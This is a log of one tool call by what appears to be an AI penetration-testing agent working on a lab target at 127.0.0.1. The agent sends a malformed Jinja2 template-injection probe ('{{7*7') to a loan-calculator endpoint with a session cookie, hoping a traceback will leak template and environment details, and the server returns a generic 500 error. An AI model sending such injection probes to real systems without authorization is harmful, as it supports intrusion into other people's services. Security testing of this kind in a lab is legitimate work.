# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-1
- **Identifier**: ssti_broken_trigger_500
- **Call ID**: 3JXamVWvFgWLDhxytWRcMiqyvmQ

## Parameters

Parameter generation took **5.40s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "ssti_broken_trigger_500",
  "params": {
    "url": "http://127.0.0.1:32785/total_loan_payments",
    "method": "GET",
    "query-params": "principal={{7*7&payment=212.47&term=60",
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aq5SOw.d6Ig6TnaQG8eioiS2MTz4ZV6VBc",
    "https": "auto",
    "redirect-times": 0,
    "show-request": "yes",
    "timeout": 10
  },
  "call_expectations": "~3s, expect 500 Internal Server Error with Jinja2 traceback revealing template file name, line number, and environment details"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aq5SOw.d6Ig6TnaQG8eioiS2MTz4ZV6VBc'
https: auto
method: GET
query-params: principal={{7*7&payment=212.47&term=60
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32785/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32785/total_loan_payments)
[info] request packet (305 bytes):
GET /total_loan_payments?principal=%7B%7B7%2A7&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32785
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aq5SOw.d6Ig6TnaQG8eioiS2MTz4ZV6VBc


[info] remote 127.0.0.1:32785 is open
[info] dns: 189ns, connect: 257.937µs, server: 10.233677ms, total: 11.437216ms
[info] response: HTTP/1.1 500 INTERNAL SERVER ERROR (body size: 265)
[info] request packet [size:305] saved to /home/djx/yakit-projects/temp/http-request-41448787.txt
[info] response packet [size:530] saved to /home/djx/yakit-projects/temp/http-response-3775944729.txt
[info] response packet (530 bytes):
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Fri, 04 Dec 2026 09:27:17 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>

``````````

## STDERR

(empty)
